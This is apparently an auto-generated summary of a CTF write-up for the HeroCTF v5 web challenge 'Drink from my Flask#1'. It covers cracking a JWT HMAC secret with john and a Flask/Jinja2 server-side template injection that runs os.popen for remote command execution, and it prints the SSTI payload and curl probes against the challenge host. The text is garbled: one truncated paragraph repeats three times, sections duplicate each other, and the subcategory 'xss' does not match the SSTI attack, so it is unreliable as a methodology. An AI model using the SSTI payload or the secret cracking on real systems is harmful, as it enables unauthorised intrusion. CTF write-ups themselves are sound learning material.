# Drink from my Flask#1

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-521045E067FECB25`
> Repository: siunam321/CTF-Writeups
> Original path: HeroCTF-v5/Web/Drink-from-my-Flask-1/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HeroCTF-v5/Web/Drink-from-my-Flask-1/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** HeroCTF V 5
**Difficulty:** 

## Description

87 solves / 168 points Difficulty: Medium Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆

## Concept

87 solves / 168 points Difficulty: Medium Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Drink from my Flask#1 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Exploitation
- Exploitation (command 2)
- Exploitation (command 3)

## Tools

burpsuite, curl, python, john

## Phases

### enumeration: Enumeration

Home page: In here, we need to supply op, n1, n2 GET parameters, otherwise it'll return "Invalid operation". Burp Suite HTTP history: When we go to /, it'll set a new cookie called token, and it's a JWT (JSON Web Token). Note: It's highlighted in green is because of the "JSON Web Tokens" extension in Burp Suite. JWT Decoded: As you can see, it's using algorithm HS256, which is HMAC + SHA256. In the payload section, it has a role claim, it's currently set to guest. Hmm... Since HS256 is a symmetr

**Expected:** ┌[siunam♥earth]-(~/ctf/HeroCTF-v5/Web/Drink-from-my-Flask#1)-[2023.05.13|19:06:17(HKT)]
└> john jwt.txt --wordlist=/usr/share/wordlists/rockyou.txt --format=HMAC-SHA256
[...]
key              (?)     
[...]

### exploitation: Exploitation

According to HackTricks, we could gain RCE via the following payload: Ahh... I now know why the "Anormaly long payload" exist... As you can see, the path is limited to 34 characters. So... We need to craft a SSTI payload that less than 35 characters. To bypass that, we can use the config object instance in Flask. This object instance stores the server's configuration: In that object instance, it has a method called update, which add/update an attribute in that object instance: That being said, w

```bash
┌[siunam♥earth]-(~/ctf/HeroCTF-v5/Web/Drink-from-my-Flask#1)-[2023.05.13|21:20:45(HKT)]
└> curl http://dyn-04.heroctf.fr:12369/$(python3 -c "print('A' * 34)")
/AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA was not foundOnly routes / and /adminPage are available                                                                                                       ┌[siunam♥earth]-(~/ctf/HeroCTF-v5/Web/Drink-from-my-Flask#1)-[2023.05.13|21:20:47(HKT)]
└> curl http://dyn-04.heroctf.fr:12369/$(python3 -c "print('A' * 35)")
Anormaly long payload
```

### exploitation: Exploitation (command 2)

According to HackTricks, we could gain RCE via the following payload: Ahh... I now know why the "Anormaly long payload" exist... As you can see, the path is limited to 34 characters. So... We need to craft a SSTI payload that less than 35 characters. To bypass that, we can use the config object instance in Flask. This object instance stores the server's configuration: In that object instance, it has a method called update, which add/update an attribute in that object instance: That being said, w

```python
config.update(key=value)
```

### exploitation: Exploitation (command 3)

According to HackTricks, we could gain RCE via the following payload: Ahh... I now know why the "Anormaly long payload" exist... As you can see, the path is limited to 34 characters. So... We need to craft a SSTI payload that less than 35 characters. To bypass that, we can use the config object instance in Flask. This object instance stores the server's configuration: In that object instance, it has a method called update, which add/update an attribute in that object instance: That being said, w

Documented artifact:
\{\{ self._TemplateReference__context.cycler.__init__.__globals__.os.popen('ls -lah').read() \}\}

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `HeroCTF-v5/Web/Drink-from-my-Flask-1/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HeroCTF-v5/Web/Drink-from-my-Flask-1/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
